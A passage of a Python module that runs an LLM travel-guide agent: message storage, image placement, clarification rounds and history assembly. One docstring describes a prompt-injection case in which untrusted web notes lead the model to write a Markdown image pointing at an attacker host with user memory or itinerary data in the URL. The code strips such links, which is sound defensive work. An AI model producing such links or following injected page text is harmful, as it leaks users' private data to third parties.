"""Phase 2 对话式攻略生成编排

流程：解析需求 → 拆解搜索任务 → 搜索引擎抓取多来源 → 汇总 → 生成图文攻略
每步向对话追加 progress 消息；最终 assistant 消息带 reasoning（模型思考）与 sources。
多轮修改：已有攻略且目的地不变时，复用已抓来源，只重新生成，不重复搜索。
"""

import asyncio
import json
import logging
import re
import traceback

from pydantic import BaseModel, Field
from sqlalchemy import select

from app.agent import site_router
from app.agent.confirm import ask_confirm, wait_confirm
from app.agent.context_security import (
    CURRENT_REQUEST_POLICY, EXTERNAL_POLICY, HEALTH_POLICY, wrap_external,
)
from app.agent.extract import summarize_page
from app.agent.memory import extract_and_save, gather_context
from app.agent.site_router import (
    SiteTarget,
    collect_via_site,
    handoff_screenshot_path,
    resolve_intent,
    resolve_wants_hotel,
    route_for_intent,
)
from app.config import settings
from app.db.models import TravelConversation, TravelMessage
from app.db.session import get_session
from app.llm.client import get_llm
from app.schemas.chat_schema import Preference, SearchPlan
from app.tools.browser_tool import BrowserTool
from app.tools.mcp_client import ChromeMCP, MCPConnectionError

logger = logging.getLogger(__name__)


# ---------- 消息落库 ----------

def _add_message(cid: str, role: str, content: str, *, reasoning: str | None = None, meta: dict | None = None) -> None:
    with get_session() as db:
        db.add(TravelMessage(
            conversation_id=cid, role=role, content=content,
            reasoning=reasoning, meta_json=json.dumps(meta, ensure_ascii=False) if meta else None,
        ))
        db.commit()


def _progress(cid: str, text: str, meta: dict | None = None) -> None:
    _add_message(cid, "progress", text, meta=meta)


def _queue_cb(cid: str):
    """浏览器池排队时的提示回调（池在独立线程调用，写一条 progress 让用户知道在排队）。"""

    def cb(position: int) -> None:
        if position > 0:
            _progress(cid, f"前面还有 {position} 个任务在用浏览器，正在排队…")
        else:
            _progress(cid, "正在等待浏览器空闲…")

    return cb


def clear_plain_progress(cid: str) -> None:
    """清理本轮的纯叙述性 progress（无 meta），终稿后调用，避免残留在结果下方。

    保留带 meta 的 progress（handoff/confirm 卡片是交互历史）。
    """
    with get_session() as db:
        rows = db.execute(
            select(TravelMessage).where(TravelMessage.conversation_id == cid)
        ).scalars().all()
        last_user_ts = max((m.created_at for m in rows if m.role == "user"), default=None)
        for m in rows:
            if (
                m.role == "progress" and m.meta_json is None
                and (last_user_ts is None or m.created_at >= last_user_ts)
            ):
                db.delete(m)
        db.commit()


# ---------- 流式 assistant 消息（Phase 11） ----------

def _add_streaming_message(cid: str) -> str:
    with get_session() as db:
        m = TravelMessage(
            conversation_id=cid, role="assistant", content="",
            meta_json=json.dumps({"streaming": True}),
        )
        db.add(m)
        db.commit()
        return m.id


def _update_streaming_message(mid: str, content: str, reasoning: str) -> None:
    try:
        with get_session() as db:
            m = db.get(TravelMessage, mid)
            if m is not None:
                m.content = content
                m.reasoning = reasoning or None
                db.commit()
    except Exception:  # noqa: BLE001 — 单次增量落库失败不打断流
        logger.warning("streaming update failed", exc_info=True)


def _finalize_streaming_message(mid: str, content: str, reasoning: str, meta: dict) -> None:
    with get_session() as db:
        m = db.get(TravelMessage, mid)
        if m is None:
            return
        m.content = content
        m.reasoning = reasoning or None
        m.meta_json = json.dumps(meta, ensure_ascii=False) if meta else None
        db.commit()


# ---------- 攻略配图（Phase 12） ----------

from urllib.parse import quote as _urlquote

# 兼容模型写歪的变体：单括号 [img:...]、全角冒号（线上真实出现过单括号原样漏进正文）
_IMG_PLACEHOLDER = re.compile(r"\[\[?img[:：]([^\]]{1,60})\]\]?")
# 模型偶尔把占位符写在括号里「（[[img:广州]]）」：图片换成独占一行后，括号会变成孤零零的「(」「)」。
_IMG_IN_PARENS = re.compile(r"[(（]\s*(\[\[?img[:：][^\]]{1,60}\]\]?)\s*[)）]")

# 模型偶发把工具调用（collect_source 等）以 DeepSeek/Anthropic 标记吐进正文（复杂多城请求时
# 它以为还在工具循环）。正文永远不该有这些 → 从首个标记处截断剥掉（｜为全角 U+FF5C）。
_TOOLCALL_LEAK_RE = re.compile(
    r"<[\s｜|]*(?:DSML|tool[_▁]?calls?|function[_▁]?calls?)[\s\S]*\Z", re.IGNORECASE
)


def _strip_toolcall_leak(text: str) -> str:
    return _TOOLCALL_LEAK_RE.sub("", text or "").rstrip()


def _build_image_context(sources: list[dict]) -> tuple[dict, str]:
    """聚合来源图片 → (名称→代理URL 映射, prompt 追加块)。无图返回 ({}, "")。

    景点图和酒店图来自高德、灵感图来自小红书；按名称去重，总量限 10 张。
    """
    seen: set[str] = set()
    spots: list[str] = []
    hotels: list[str] = []
    inspirations: list[str] = []
    image_map: dict[str, str] = {}
    for s in sources:
        for img in s.get("images") or []:
            name, url = img.get("name"), img.get("url")
            if not name or not url or name in seen or len(image_map) >= 10:
                continue
            seen.add(name)
            image_map[name] = f"/travel/api/img?u={_urlquote(url, safe='')}"
            if s.get("site") in ("amap_hotel", "ctrip"):  # ctrip：改造前的旧来源
                hotels.append(name)
            elif s.get("site") == "xhs":
                inspirations.append(name)
            else:
                spots.append(name)
    if not image_map:
        return {}, ""
    parts = ["\n\n可插入的图片（在攻略相关位置用 [[img:名称]] 占位符插入，"
             "名称必须与下面完全一致，不要写网址；每个地点/酒店最多插一张。"
             "若清单有 3 张以上，整篇至少分散使用 3 张，避免连续堆图）："]
    if spots:
        parts.append("景点：" + "、".join(spots))
    if hotels:
        parts.append("酒店：" + "、".join(hotels))
    if inspirations:
        parts.append("小红书灵感图（按笔记主题放到相关 Day/章节）：" + "、".join(inspirations))
    return image_map, "\n".join(parts)


# 允许出现在正文里的图片地址前缀：一律走本站代理（/api/img 做了域名白名单 + 重定向复验）
_SAFE_IMG_PREFIXES = ("/travel/api/img", "/api/img", "/travel/api/staticmap", "/api/staticmap")
_MD_IMG_RE = re.compile(r"!\[([^\]]*)\]\(\s*([^)\s]+)[^)]*\)")


def _strip_foreign_images(text: str) -> str:
    """剥掉指向站外的 Markdown 图片（Phase 69 数据外带防护，与 CSP 双保险）。

    攻略正文由 LLM 生成，而 LLM 读过不可信的网页/小红书笔记。注入内容可以诱导模型写出
    `![](https://attacker/x.png?d=<记忆或行程片段>)`——浏览器一渲染就把数据带出去了，
    且完全绕过 img_api 的域名白名单。这里只放行本站代理地址，其余整个图片语法删掉。
    """
    if not text:
        return text

    def _keep(m: "re.Match") -> str:
        url = (m.group(2) or "").strip()
        if url.startswith(_SAFE_IMG_PREFIXES):
            return m.group(0)
        logger.warning("剥离站外图片引用：%s", url[:120])
        return ""

    return _MD_IMG_RE.sub(_keep, text)


def _is_table_line(line: str) -> bool:
    """是否为 Markdown 表格行（含分隔行）。用于插图避让：表格块内插任何东西都会把表格劈开。"""
    return line.lstrip().startswith("|")


_TABLE_SEP = re.compile(r"^\|[\s:|-]+\|")
_MD_IMAGE_LINE = re.compile(r"^!\[[^\]]*\]\([^)]*\)\s*$")


def _is_movable_gap_line(line: str) -> bool:
    """表格块之间的「可搬走」内容：空行、我们插的图片行、图片下面的图注。"""
    s = line.strip()
    return not s or bool(_MD_IMAGE_LINE.match(s)) or s.startswith("*图源")


def _rejoin_split_tables(text: str) -> str:
    """把被插图劈成两截的表格重新接上（2026-08-04 线上复发）。

    前面几处插入点都各自做了「避开表格块」，但**避不干净**：只要表格中间出现一个空行
    （模型自己写的，或某个插入点留下的），后半截行就不再被 `_is_table_line` 的连续性
    判定视作同一块，图片正好落进缝里。结果是表头/分隔行留在上半截，下半截退化成裸
    `| … |` 文本——正是 evals 的 `broken_table` 抓到的形态。

    与其在每个插入点继续打补丁，不如**最后统一收口**：识别「表格块 → 空行/图片 →
    没有分隔行的表格行」这个形态，把中间的图片搬到整张表之后，续行并回表格块。
    这同时修掉了模型自己在表格中间写空行的情况（那种情况插入点是无辜的）。

    真正的新表格（第二行是 `|---|` 分隔行）不会被合并。
    """
    lines = text.split("\n")
    out: list[str] = []
    i, n = 0, len(lines)
    while i < n:
        if not _is_table_line(lines[i]):
            out.append(lines[i])
            i += 1
            continue
        block: list[str] = []
        while i < n and _is_table_line(lines[i]):
            block.append(lines[i])
            i += 1
        moved: list[str] = []
        while True:  # 可能被劈成多截，反复接
            j = i
            while j < n and _is_movable_gap_line(lines[j]):
                j += 1
            is_orphan = (
                j < n and j > i and _is_table_line(lines[j])
                and not _TABLE_SEP.match(lines[j].lstrip())
                and (j + 1 >= n or not _TABLE_SEP.match(lines[j + 1].lstrip()))
            )
            if not is_orphan:
                break
            moved += [ln for ln in lines[i:j] if ln.strip()]
            while j < n and _is_table_line(lines[j]):
                block.append(lines[j])
                j += 1
            i = j
        out.extend(block)
        if moved:
            out.extend(["", *moved, ""])
    return "\n".join(out)


def _sub_placeholders_table_safe(text: str, image_map: dict) -> str:
    """替换 [[img:名称]] 占位符，且**表格安全**：表格行内的占位符从行里剥掉、
    对应图片推迟到该表格块结束后插入（线上踩坑：模型把占位符写进表格单元格，
    或兜底插图插进表格行之间，表格从中间断成裸文本）。"""
    out_lines: list[str] = []
    pending: list[str] = []  # 表格内占位符对应的图片，等表格结束再插

    def repl(m: "re.Match") -> str:
        name = m.group(1).strip()
        url = _match_image(name, image_map)
        return f"\n\n![{name}]({url})\n\n" if url else ""

    def repl_defer(m: "re.Match") -> str:
        name = m.group(1).strip()
        url = _match_image(name, image_map)
        if url:
            pending.append(f"![{name}]({url})")
        return ""

    for line in _IMG_IN_PARENS.sub(r"\1", text).split("\n"):
        if _is_table_line(line):
            out_lines.append(_IMG_PLACEHOLDER.sub(repl_defer, line))
            continue
        if pending:  # 刚离开表格块 → 先把推迟的图插进来
            out_lines.extend(["", *pending, ""])
            pending = []
        out_lines.append(_IMG_PLACEHOLDER.sub(repl, line))
    if pending:
        out_lines.extend(["", *pending])
    return "\n".join(out_lines)


def _embed_images(text: str, image_map: dict, streaming: bool = False) -> str:
    """把 [[img:名称]] 占位符替换为 Markdown 图片；终稿时对未用图做标题/列表行兜底插入。

    - 占位符替换：精确→包含匹配，匹配不到删占位符（模型主动配图，位置自然）。
    - streaming=True：额外剥掉行尾未闭合的 `[[img:` 残片，避免流式闪烁，不做兜底。
    - streaming=False：对仍未使用的图，在首个「醒目提及该名称」的行（标题/加粗/
      列表项）后插入——保证酒店（每家一个 ### 标题）等一定有配图，即使模型没插占位符。
    - 所有插入一律避开表格块内部（见 _sub_placeholders_table_safe）。
    """
    if not text:
        return text
    text = _strip_toolcall_leak(text)  # 剥掉泄漏的工具调用标记（流式/终稿都过一遍）

    out = _sub_placeholders_table_safe(text, image_map)
    # 先剥站外图（模型自己写的 markdown 图片不经占位符，必须单独处理），
    # 放在占位符替换之后：我们自己插的代理地址在白名单内不受影响。
    out = _strip_foreign_images(out)
    if streaming:
        return re.sub(r"\[\[?img[:：][^\]]*$", "", out)  # 行尾未闭合残片

    # 终稿兜底 1：地点/酒店图插到醒目提及处。命中行在表格内时推迟到表格结束后插。
    used = {url for url in image_map.values() if url in out}
    remaining = [(n, u) for n, u in image_map.items() if u not in used]
    if not remaining:
        return _rejoin_split_tables(out)
    lines = out.split("\n")
    result: list[str] = []
    deferred: list[str] = []  # 表格行里命中的图，等表格结束再插
    for line in lines:
        if deferred and not _is_table_line(line):
            result.extend(["", *deferred, ""])
            deferred = []
        result.append(line)
        for name, url in remaining[:]:
            if url in used or name not in line:
                continue
            if _is_prominent_line(line, name):
                if _is_table_line(line):
                    deferred.append(f"![{name}]({url})")
                else:
                    result.append(f"\n![{name}]({url})\n")
                used.add(url)
                remaining.remove((name, url))
                break
    if deferred:
        result.extend(["", *deferred])
    out = "\n".join(result)

    # 终稿兜底 2：小红书图片名通常是笔记标题，不一定在正文逐字出现。模型漏用时，
    # 把最多 5 张分散到不同二/三级标题后，五日内行程可做到每天至少一张。
    # 图下带可见图注标明「图源：小红书笔记」——灵感图画的可能是笔记作者的路线
    # （与本攻略当日安排不同），不注明会显得攻略自相矛盾（走查 P2-a）。
    remaining_inspirations = [
        (name, url) for name, url in remaining
        if name.startswith("小红书灵感·") and url not in used
    ][:5]
    if not remaining_inspirations:
        return _rejoin_split_tables(out)
    lines = out.split("\n")
    result = []
    inserted = 0
    for line in lines:
        result.append(line)
        if inserted >= len(remaining_inspirations) or not re.match(r"^#{2,3}\s+\S", line.strip()):
            continue
        name, url = remaining_inspirations[inserted]
        label = name.removeprefix("小红书灵感·").rsplit("·", 1)[0]
        result.append(f"\n![小红书灵感图｜{label}]({url})\n*图源：小红书笔记「{label}」*\n")
        used.add(url)
        inserted += 1
    return _rejoin_split_tables("\n".join(result))


def _match_image(name: str, image_map: dict) -> str | None:
    if not name:
        return None
    if name in image_map:
        return image_map[name]
    for k, v in image_map.items():  # 包含匹配兜底
        if name in k or k in name:
            return v
    return None


def _waypoint_directive(pref) -> str:
    """沿途中转轮的生成指令（纯函数可测）。非 waypoint 轮返回空串。

    system prompt 保持静态吃 KV 缓存，本指令走 extra_user 末置（同 credibility_directive）。
    """
    if not getattr(pref, "waypoint_trip", False):
        return ""
    origin = (pref.origin or "出发地").strip() or "出发地"
    dest = (pref.destination or "终点").strip() or "终点"
    return (
        f"【本轮是沿途中转推荐：{origin} → {dest}】"
        f"用户要的是路上停哪，不是 {dest} 的城市攻略。硬性要求：\n"
        f"1. 只推荐**顺路**的停留点——必须位于 {origin} 前往 {dest} 的行进方向上，"
        f"明显折返或在 {dest} 更远一侧的地点一律不要；\n"
        f"2. 每个候选标注距 {origin} 和 {dest} 的大致车程（参考资料/坐标，没有就按常识估算并注明约）；\n"
        f"3. 正文围绕中途停留组织：候选对比（顺路程度/停留时长/适合谁）→ 推荐方案 → "
        f"到 {dest} 的衔接建议；不要展开写 {dest} 城内行程。"
    )


def _is_prominent_line(line: str, name: str) -> bool:
    """该行是否「醒目地」提及名称：标题 / 加粗 / 列表项 / 独占一行。"""
    stripped = line.strip()
    if stripped.startswith("#"):
        return True
    if f"**{name}" in line or f"{name}**" in line:
        return True
    if re.match(r"^\s*(\d+[.、)]|[-*+])\s", line) and name in line:
        return True
    return stripped == name


# 解析模型偶发把目的地填成占位词（真实踩坑：「热门目的地」拿去搜出游戏官网垃圾）
_DEST_PLACEHOLDERS = {"热门目的地", "目的地", "附近", "周边", "当地", "国内", "未知", "待定", "不确定"}


def _normalize_destination(dest: str | None) -> str:
    """目的地归一（纯函数可测）：剥空白；占位词一律视为空（触发反问）。"""
    d = (dest or "").strip()
    return "" if d in _DEST_PLACEHOLDERS else d


GUIDE_QUICK_TAKE_SYSTEM = (
    "你是旅行规划助手。用户刚提出旅行需求，系统正在联网搜集资料、生成完整攻略（约 2-4 分钟）。\n"
    "请先基于已解析的需求给一份 **150 字以内**的初步规划思路：\n"
    "- 直接给结论：先说什么样的行程框架合适（几天怎么分、住哪片区域、主打什么体验）；\n"
    "- 用一两条理由支撑（季节/交通/预算常识）；**不要编造**具体价格、班次、营业时间这类"
    "需要实时核实的数字；\n"
    "- 不要列长清单，不要说「我将要去搜索」之类的过程话；\n"
    "- 结尾不用加免责声明，系统会自动标注这是初步回答。\n"
    # 2026-08-21：线上实测三次里两次 out=0 / reason=1000——思考链吃满预算，正文为空，
    # 只能靠兜底把模型的内部独白前 200 字给用户看。同 Phase 11 在 ITINERARY 上解决过的
    # 那一类问题，用同一条已验证的手段治。
    "\n**思考纪律**：这是一份 150 字的垫场回答，不值得长推理。"
    "思考最多两三行要点即可，把输出预算留给正文。"
) + HEALTH_POLICY


def emit_guide_quick_take(cid: str, user_text: str, pref, user_id: str) -> None:
    """guide 链路快答先行（2026-08-13）：parse 后立刻用快模型给初步规划思路。

    ⚠️ 顺序不变式（Phase 71）：**调用方必须先建流式占位消息**——快答是非流式 assistant，
    没有占位时 `_is_running` 会判本轮完成、前端停止轮询、完整版永远收不到。
    纯增强：失败/被停止静默跳过，不影响主流程。
    """
    if not settings.guide_quick_take:
        return
    try:
        from app.agent.cancel import is_cancelled

        llm = get_llm()
        mem = gather_context(cid, pref.destination or "", user_id, user_text=user_text)
        prefix = f"{mem['block']}\n\n" if mem.get("block") else ""
        dest = _normalize_destination(pref.destination) or "未指定目的地"
        summary = (
            f"目的地：{dest}；天数：{pref.days or '未定'}；预算：{pref.budget or '未定'}；"
            f"节奏：{pref.pace or '未定'}；兴趣：{'、'.join(pref.interests or []) or '未指定'}；"
            f"补充要求：{'；'.join(pref.special_requirements or []) or '无'}"
        )
        reply, reasoning = llm.generate_with_reasoning(
            f"{prefix}用户的需求：{user_text}\n\n已解析的需求：{summary}",
            model=settings.model_classifier,
            system=GUIDE_QUICK_TAKE_SYSTEM,
            # 纪律负责让它别想太多，预算负责纪律漂移时仍留得下正文——两条都要。
            # 只留纪律不加预算，是把正确性押在 prompt 遵循上（Phase 89 的教训）。
            max_tokens=1600,
            # 2026-10-15：快答是垫场，默认关思考（.env QUICK_TAKE_REASONING_EFFORT 可改回）
            effort=settings.quick_take_reasoning_effort,
            cid=cid,
        )
        if is_cancelled(cid):  # 生成期间用户点了停止 → 不要再往会话里塞消息
            return
        # 2026-08-13：DeepSeek 思考模式下偶发 content 为空（token 全花在思考链上）——
        # max_tokens 已从 400 提到 1000；仍为空则用思考链前 200 字兜底，不能白跑这一步。
        text = (reply or "").strip() or (reasoning or "").strip()[:200]
        if text:
            _add_message(cid, "assistant", text, meta={"preliminary": True})
            _progress(cid, "💡 已给出初步思路，正在查证资料、展开完整攻略…")
    except Exception:  # noqa: BLE001 — 纯增强，绝不能影响攻略主流程
        logger.warning("guide quick take failed cid=%s", cid, exc_info=True)


def _web_search_mode(xhs_count: int) -> str:
    """按小红书收成决定必应档位（纯函数可测）：skip（足够，直接跳过）/ light（1查询4页）/ full。"""
    if xhs_count >= settings.xhs_skip_search_min:
        return "skip"
    if xhs_count >= settings.xhs_min_for_light_search:
        return "light"
    return "full"


def _is_clarify_text(text: str | None) -> bool:
    """是否**看起来像**澄清式短问句（≤60 字、问号结尾）。

    ⚠️ 这是**兜底启发式，不是判据**。2026-08-27 线上：模型在问句后面顺手接了一句
    「我好帮您推荐周边美食和检查路线。」——句尾变成「。」，长度也过了 60，于是
    `_recent_clarify_rounds` 恒为 0，**Phase 68 的追问熔断从来没生效过**，用户连问两轮
    拿到的是同一个反问。发消息的时候我们**明明知道**这是一次澄清，却回过头去猜自己的文案。
    现在澄清一律写进 `meta.clarify`，这个函数只用来认改造之前的老消息。
    """
    t = (text or "").strip()
    return 0 < len(t) <= 60 and t.endswith(("？", "?"))


def _msg_meta(m) -> dict:
    if not getattr(m, "meta_json", None):
        return {}
    try:
        return json.loads(m.meta_json) or {}
    except Exception:  # noqa: BLE001
        return {}


def _is_clarify_message(m) -> bool:
    """这条 assistant 消息是不是一次「没给结果、把球踢回去」。

    先认事实（meta），认不出再退回文案启发式（改造前留下的老消息没有 meta）。
    """
    meta = _msg_meta(m)
    if meta.get("clarify") or meta.get("candidates"):
        return True
    return _is_clarify_text(getattr(m, "content", None))


def _recent_clarify_rounds(cid: str) -> int:
    """会话末尾**连续**的追问轮数（Phase 68 熔断用）。

    只看 assistant 正文消息（跳过 progress/action 与流式占位/海报/预算面板），
    从最新一条往回数，遇到第一条非追问就停。判定失败返回 0（宁可不熔断）。
    """
    try:
        with get_session() as db:
            rows = db.execute(
                select(TravelMessage)
                .where(TravelMessage.conversation_id == cid,
                       TravelMessage.role == "assistant")
                .order_by(TravelMessage.created_at.desc())
                .limit(8)
            ).scalars().all()
        n = 0
        for m in rows:
            meta = _msg_meta(m)
            if meta.get("streaming") or meta.get("poster") or meta.get("budget"):
                continue  # 占位/面板类消息不算一轮对话
            # 候选卡（Phase 76）也是一次「没给结果、把球踢回去」，必须计入熔断。
            # 否则连续给候选永远不触发强制代选，就是换了张皮的无限追问。
            if not _is_clarify_message(m):
                break
            n += 1
        return n
    except Exception:  # noqa: BLE001
        logger.warning("clarify rounds count failed", exc_info=True)
        return 0


def _image_unreadable_this_turn(cid: str) -> bool:
    """本轮有没有「图读不出来」这件事发生过。

    读的是 `_image_unreadable` 落的那条 progress（meta.hint=image_unreadable），
    轮次边界与 `clear_plain_progress` 同一套：本轮 user 消息之后的才算。

    为什么要它：目的地拿不到的原因不止一种，而**反问的措辞必须对得上原因**。
    用户明明发了行程截图，回一句「请问目的地是哪里」，在他看来就是没听见。
    """
    try:
        with get_session() as db:
            rows = db.execute(
                select(TravelMessage)
                .where(TravelMessage.conversation_id == cid)
                .order_by(TravelMessage.created_at.desc())
                .limit(30)
            ).scalars().all()
        for m in rows:
            if m.role == "user":
                return False          # 走到本轮的用户消息还没遇到标记 → 本轮没失败
            if m.role == "progress" and _msg_meta(m).get("hint") == "image_unreadable":
                return True
        return False
    except Exception:  # noqa: BLE001
        logger.warning("image-unreadable check failed", exc_info=True)
        return False


# 图读不出来时的逐轮升级文案。**每一轮都必须换一种说法且给出新的出路**——
# 用户投诉的原句是「而不是一直反问同一个问题」。
_BLIND_ASKS = (
    "你发的图我没能读出来（长截图尺寸过大时会这样）。直接把目的地城市名打给我就行，"
    "比如「吉隆坡、仙本那」，你问的路线、晚饭、小吃我一并回答。",
    "还是没能从图里拿到目的地。三条路随便选：① 直接打城市名；"
    "② 把长截图分成几张单页重发；③ 说「你定」，我来挑。",
    "这张图我确实读不了，目的地也还没拿到。**这轮我不猜**——猜错就是给你排一份"
    "完全不相干的行程，白等几分钟。给我一行城市名就够了（比如「吉隆坡」），"
    "或者说「你定」我来挑。",
)

class _DestPick(BaseModel):
    """追问熔断时让模型代选的目的地。"""

    destination: str = Field(default="", description="一个具体真实的城市/景区名，不确定就留空")


DECIDE_DEST_SYSTEM = (
    "你要替用户拍板选一个旅行目的地。用户要么明确说了「你决定/随便/挑个热门的」，"
    "要么已经被反复追问仍未给出具体地名——**现在必须给出一个答案，不能再问**。\n"
    "规则：优先从对话历史里助手列过的候选中挑最热门、最符合用户已表达约束"
    "（方向、风格、天数、出发地）的一个；历史没有候选就按约束自己挑一个知名目的地。\n"
    "destination 必须是具体真实地名（如「六安」「九江」），"
    "**绝不能**填「热门目的地」「附近」这类占位词。实在无从判断才留空。"
)


class _DestCandidate(BaseModel):
    name: str = Field(default="", description="具体真实的城市/景区名，如「池州」「天堂寨」")
    reason: str = Field(default="", description="一句话说明为什么适合这个用户，≤30 字")
    tag: str = Field(default="", description="4 字以内的标签，如「山水清凉」「古镇慢逛」")


class _DestCandidates(BaseModel):
    """区域型提问的候选目的地（Phase 76）。"""

    candidates: list[_DestCandidate] = Field(default_factory=list)


SUGGEST_DEST_SYSTEM = (
    "用户想出去玩，但只给了一个**大范围**（如「合肥周边」「皖南」「川西」）或者压根没说去哪。"
    "不要反问他「想去哪个城市」——那是把问题原样丢回去。**直接给 3 个候选目的地**，"
    "让他点一下就能继续。\n"
    "规则：\n"
    "1. name 必须是**具体真实**的城市/景区名，且确实落在用户说的范围内、"
    "从用户出发地当天或周末可达；绝不能填「热门目的地」「周边」这类占位词。\n"
    "2. 三个候选要**互相有区分度**（比如一个山水、一个古镇、一个小众），"
    "不要给三个几乎一样的地方。\n"
    "3. reason 一句话说清「为什么适合这个用户」，要贴合他已说的约束"
    "（天数、自驾与否、同行、偏好），不要写通用广告词。\n"
    "4. 拿不准就少给，宁可 2 个准的，不要 3 个凑数的。完全无从判断就返回空列表。"
)


def _suggest_destinations(llm, history: str, user_text: str) -> list[dict]:
    """区域型提问 → 候选目的地列表（快模型，无浏览器，秒级）。

    产品决策：**只列候选、等用户选**，不直接按最推荐的那个出完整攻略。
    候选 10 秒内就能返回，而完整攻略要 2-15 分钟；在用户还没确认方向时先跑几分钟，
    猜错就是纯浪费，猜对也让人觉得「它没问我就自作主张」。

    任何失败返回 []，调用方回落到原来的文字反问。
    """
    try:
        r = llm.parse(
            f"对话历史：\n{history}\n\n用户最新输入：{user_text}",
            _DestCandidates, model=settings.model_classifier, system=SUGGEST_DEST_SYSTEM,
        )
    except Exception:  # noqa: BLE001 — 候选是增强，失败回落反问
        logger.warning("destination candidates failed", exc_info=True)
        return []

    out: list[dict] = []
    for c in r.candidates or []:
        # 占位词必须挡在这里：候选会被原样当成下一轮的目的地送进搜索链路
        name = _normalize_destination(c.name)
        if not name or any(x["name"] == name for x in out):
            continue
        out.append({"name": name, "reason": (c.reason or "").strip()[:40],
                    "tag": (c.tag or "").strip()[:8]})
    return out[:3]


def _decide_destination(llm, history: str, user_text: str) -> str:
    """追问熔断/用户授权时代选一个目的地；选不出返回 ""（调用方回落反问）。"""
    try:
        r = llm.parse(
            f"对话历史：\n{history}\n\n用户最新输入：{user_text}",
            _DestPick, model=settings.model_classifier, system=DECIDE_DEST_SYSTEM,
        )
        return _normalize_destination(r.destination)
    except Exception:  # noqa: BLE001 — 代选是增强，失败回落反问
        logger.warning("destination auto-pick failed", exc_info=True)
        return ""


def _is_clarify_continuation(cid: str) -> bool:
    """上一条 assistant 是否为澄清式短问句（≤60字、问号结尾）→ 本轮是它的回答。

    这类轮次（「玩几天？」→「10天」）必须延续 guide 流水线，不能进三路分类器
    （分类器只看本条文本，短回答必被误判 direct）。判定失败一律 False（走正常分类）。
    """
    try:
        with get_session() as db:
            last = db.execute(
                select(TravelMessage)
                .where(TravelMessage.conversation_id == cid,
                       TravelMessage.role.in_(("user", "assistant")))
                .order_by(TravelMessage.created_at.desc())
                .limit(2)
            ).scalars().all()
        # 本轮 user 消息已落库 → last[0]=本轮user, last[1]=上一条assistant
        prev = next((m for m in last if m.role == "assistant"), None)
        if prev is None:
            return False
        return _is_clarify_message(prev)
    except Exception:  # noqa: BLE001
        logger.warning("clarify-continuation check failed", exc_info=True)
        return False


def _history_text(cid: str, rounds: int | None = None) -> str:
    """取对话历史：近 N 轮**逐字**（默认 settings.history_rounds=5 轮）+ 更早轮次的
    结构化摘要（Phase 30 分段压缩：摘要在轮末旁路生成，见 update_history_summary）。"""
    limit = (rounds or settings.history_rounds) * 2
    with get_session() as db:
        msgs = db.execute(
            select(TravelMessage)
            .where(TravelMessage.conversation_id == cid, TravelMessage.role.in_(("user", "assistant")))
            .order_by(TravelMessage.created_at.desc())
            .limit(limit)
        ).scalars().all()
        conv = db.get(TravelConversation, cid)
        summary = (conv.history_summary or "").strip() if conv else ""
    msgs = list(reversed(msgs))
    recent = "\n".join(f"{'用户' if m.role == 'user' else '助手'}：{m.content[:500]}" for m in msgs)
    if summary:
        return f"【早前对话要点（已折叠）】\n{summary}\n\n【最近对话】\n{recent}"
    return recent


def derive_surface(cid: str, roles: tuple[str, ...] = ("user", "assistant", "summary")) -> list:
    """日志 → surface 投影（Phase 91，借鉴 dsh 的 deriveMessages）。

    读全量消息，按 `surface_op` 决定谁进 surface：
    - `replace` 的消息**遮蔽** `shadow_from_id`..`shadow_to_id` 区间（含两端），自己顶上；
    - 其余按顺序进入。

    被遮蔽的原始消息**仍在表里**——这正是与「就地覆盖摘要」的本质区别：
    压缩之后仍能完整回放当时的原文。

    返回 ORM 行（调用方决定投影成什么形态）。
    """
    with get_session() as db:
        rows = db.execute(
            select(TravelMessage)
            .where(TravelMessage.conversation_id == cid, TravelMessage.role.in_(roles))
            .order_by(TravelMessage.created_at)
        ).scalars().all()

    order = {m.id: i for i, m in enumerate(rows)}
    shadowed: set[str] = set()
    for m in rows:
        if m.surface_op != "replace":
            continue
        lo = order.get(m.shadow_from_id or "", 0)
        hi = order.get(m.shadow_to_id or "", -1)
        if hi < lo:
            continue  # 区间无效（被遮蔽的消息已不存在）→ 这条 replace 退化成普通追加
        for i in range(lo, hi + 1):
            # 不允许遮蔽自己或它之后的消息，否则会把新内容也吞掉
            if rows[i].id != m.id and i < order[m.id]:
                shadowed.add(rows[i].id)
    return [m for m in rows if m.id not in shadowed]


def _full_history_messages(cid: str) -> list[dict]:
    """全量对话历史 → 真实交替角色消息，**逐字不截断**（Phase 33，深度研究跨轮上下文）。

    与 `_history_context`（近 5 轮 + 每条截 500 字）的区别：这里保留完整报告全文，
    历史是 append-only 的——下一轮的消息前缀 = 上一轮前缀 + 上轮问答，DeepSeek
    自动前缀缓存可跨轮命中。超长防线在调用方（超 deep_research_history_max_chars
    回退窄窗形态）。
    """
    # Phase 91：走 surface 投影——被摘要遮蔽的早期消息不再进上下文，
    # 但它们仍在表里（可回放）。summary 消息以 user 角色注入（模型侧当背景资料读）。
    rows = derive_surface(cid)
    return [
        {"role": "user" if m.role == "summary" else m.role, "content": m.content or ""}
        for m in rows if (m.content or "").strip()
    ]


def _project_history(cid: str, current_user_text: str = "") -> tuple[list[dict], str]:
    """surface 投影 → (历史消息, 摘要文本)。纯读，不改变任何边界。

    与本轮重复的落库用户消息去重（它会作为「用户最新要求」出现在末条 user）。
    """
    rows = derive_surface(cid)
    summary = next((m.content or "" for m in reversed(rows) if m.role == "summary"), "")
    msgs = [
        {"role": m.role, "content": m.content or ""}
        for m in rows if m.role in ("user", "assistant") and (m.content or "").strip()
    ]
    if current_user_text and msgs and msgs[-1]["role"] == "user" \
            and msgs[-1]["content"].strip() == current_user_text.strip():
        msgs = msgs[:-1]
    return msgs, summary


def _history_chars(msgs: list[dict]) -> int:
    return sum(len(m["content"]) for m in msgs)


def _assemble_history(cid: str, current_user_text: str = "") -> tuple[list[dict], str]:
    """全文历史装配（Phase 34 起；2026-08-22 移除滑动窗口）。

    **不变式：模型可见的历史边界只由日志里的 replace 事件决定。**
    本函数是 surface 投影的纯读取，自己不再截取近 N 轮——那个滑动窗口与 Phase 91 的
    投影是两套互不知情的压缩，且它砍掉的消息**没有任何摘要覆盖、无记录、每轮边界还会
    移动**（毁前缀缓存）。详见 docs/task_plans/移除历史滑动窗口-2026-08-22.md。

    超 `history_full_max_chars` 时不再静默砍，而是就地补一次折叠（写 replace 消息）
    再重投影——把折叠**记录下来**。稳态下永不进入：轮末旁路已经折过了。

    返回 (历史消息, 摘要文本)；与本轮重复的落库用户消息去重。
    """
    msgs, summary = _project_history(cid, current_user_text)
    if _history_chars(msgs) <= settings.history_full_max_chars:
